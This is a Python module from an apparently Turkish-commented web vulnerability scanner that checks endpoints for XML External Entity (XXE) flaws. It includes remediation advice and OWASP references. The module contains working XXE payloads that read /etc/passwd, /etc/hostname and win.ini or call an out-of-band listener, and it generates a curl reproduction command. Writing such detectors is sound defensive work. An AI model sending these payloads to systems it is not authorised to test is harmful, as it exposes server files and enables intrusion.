"""
scanner/checks/xxe.py - GERCEK XXE (XML External Entity) tespiti.

XML kabul eden uclara, dis varlik (external entity) iceren XML govdeler gonderir:
  - OOB varlik : file yerine http://<oob>/<token> -> hedef OOB'a istek atarsa XXE var.
  - Dosya okuma: file:///etc/hostname gibi -> icerik cevaba yansirsa XXE var.

Aday ucler: kesfedilen POST form action'lari + hedef koku + yaygin XML yollari
(+ --xml-endpoint ile verilen). Salt-okunur; veri degistirmez.
"""
from __future__ import annotations

import re
from typing import List, Set
from urllib.parse import urljoin, urlparse, urlunparse

from ..models import Finding
from .base import Check, ScanContext

REMEDIATION = (
    "XML ayristiricida dis varliklari (external entities) ve DTD islemeyi kapatin. "
    "Python icin defusedxml, Java icin XMLConstants.FEATURE_SECURE_PROCESSING, "
    ".NET icin XmlResolver=null kullanin. Mumkunse XML yerine JSON tercih edin."
)
REFS = [
    "https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing",
    "https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html",
]

COMMON_XML_PATHS = ["/xml", "/api", "/api/xml", "/soap", "/upload", "/import", "/rss"]
FILE_PROBES = [
    ("file:///etc/hostname", r"^[a-z0-9._-]+\s*$"),
    ("file:///etc/passwd", r"root:.*:0:0:"),
    ("file:///c:/windows/win.ini", r"\[extensions\]|\[fonts\]|for 16-bit"),
]


class XxeCheck(Check):
    id = "xxe"
    name = "XXE"

    def __init__(self, extra_endpoints: List[str] = None) -> None:
        self.extra = extra_endpoints or []

    def _candidates(self, ctx: ScanContext) -> List[str]:
        p = urlparse(ctx.target)
        root = urlunparse((p.scheme, p.netloc, "", "", "", ""))
        urls: List[str] = []
        seen: Set[str] = set()

        def add(u: str):
            if u and u not in seen:
                seen.add(u)
                urls.append(u)

        add(ctx.target)
        for path in COMMON_XML_PATHS:
            add(urljoin(root + "/", path.lstrip("/")))
        for ip in ctx.injection_points:
            if ip.method == "POST":
                add(ip.url)
        for e in self.extra:
            add(e if "://" in e else urljoin(root + "/", e.lstrip("/")))
        return urls

    def _post_xml(self, ctx: ScanContext, url: str, body: str):
        # XML govdesini dogrudan gonder (form-encode degil).
        ctx.client.scope.assert_url(url)
        ctx.client._throttle()  # ic hiz-limiti
        import time
        start = time.perf_counter()
        resp = ctx.client.session.request(
            "POST", url, data=body.encode(),
            headers={"Content-Type": "application/xml"},
            timeout=ctx.client.timeout, allow_redirects=False,
            verify=ctx.client.verify_tls)
        ctx.client.request_count += 1
        text = resp.text
        return resp.status_code, text, time.perf_counter() - start

    def run(self, ctx: ScanContext) -> List[Finding]:
        findings: List[Finding] = []
        for url in self._candidates(ctx):
            f = self._test_url(ctx, url)
            if f:
                findings.append(f)
        return findings

    def _test_url(self, ctx: ScanContext, url: str):
        # 1) OOB varlik ile kor XXE
        if ctx.oob is not None:
            from .util import unique_marker
            token = unique_marker("xxe")
            oob_url = ctx.oob.url_for(token)  # type: ignore[attr-defined]
            body = ('<?xml version="1.0"?>'
                    '<!DOCTYPE r [<!ENTITY x SYSTEM "' + oob_url + '">]>'
                    '<r>&x;</r>')
            try:
                status, text, _ = self._post_xml(ctx, url, body)
            except Exception:  # noqa: BLE001
                status, text = None, ""
            marker = ctx.oob.marker_for(token)  # type: ignore[attr-defined]
            hit = ctx.oob.was_hit(token)  # type: ignore[attr-defined]
            if not hit:
                import time
                time.sleep(0.6)
                hit = ctx.oob.was_hit(token)  # type: ignore[attr-defined]
            if hit or (marker and marker in text):
                return self._finding(
                    url, "Kesin",
                    "Gonderilen XML'deki dis varlik OOB dinleyiciye ulasti "
                    "(kor XXE) veya yaniti hedefin cevabinda yansidi.", body)

        # 2) Dosya okuma ile XXE (yansiyan)
        for file_uri, sig in FILE_PROBES:
            body = ('<?xml version="1.0"?>'
                    '<!DOCTYPE r [<!ENTITY x SYSTEM "' + file_uri + '">]>'
                    '<r>&x;</r>')
            try:
                status, text, _ = self._post_xml(ctx, url, body)
            except Exception:  # noqa: BLE001
                continue
            if status and re.search(sig, text, re.IGNORECASE | re.MULTILINE):
                return self._finding(
                    url, "Kesin",
                    "Dis varlik '" + file_uri + "' ile sunucu dosyasi icerigi "
                    "cevaba yansidi.", body)
        return None

    def _finding(self, url, confidence, evidence, body) -> Finding:
        return Finding(
            check_id=self.id, title="XXE (XML External Entity)", severity="High",
            confidence=confidence, url=url, method="POST", param="(XML govde)",
            evidence=evidence,
            detail="XML ayristirici dis varliklari isliyor; saldirgan sunucu "
                   "dosyalarini okuyabilir veya SSRF tetikleyebilir.",
            remediation=REMEDIATION, cwe="CWE-611", references=REFS,
            repro="curl -sk -X POST '" + url + "' -H 'Content-Type: application/xml' "
                  "--data '" + body + "'",
        )
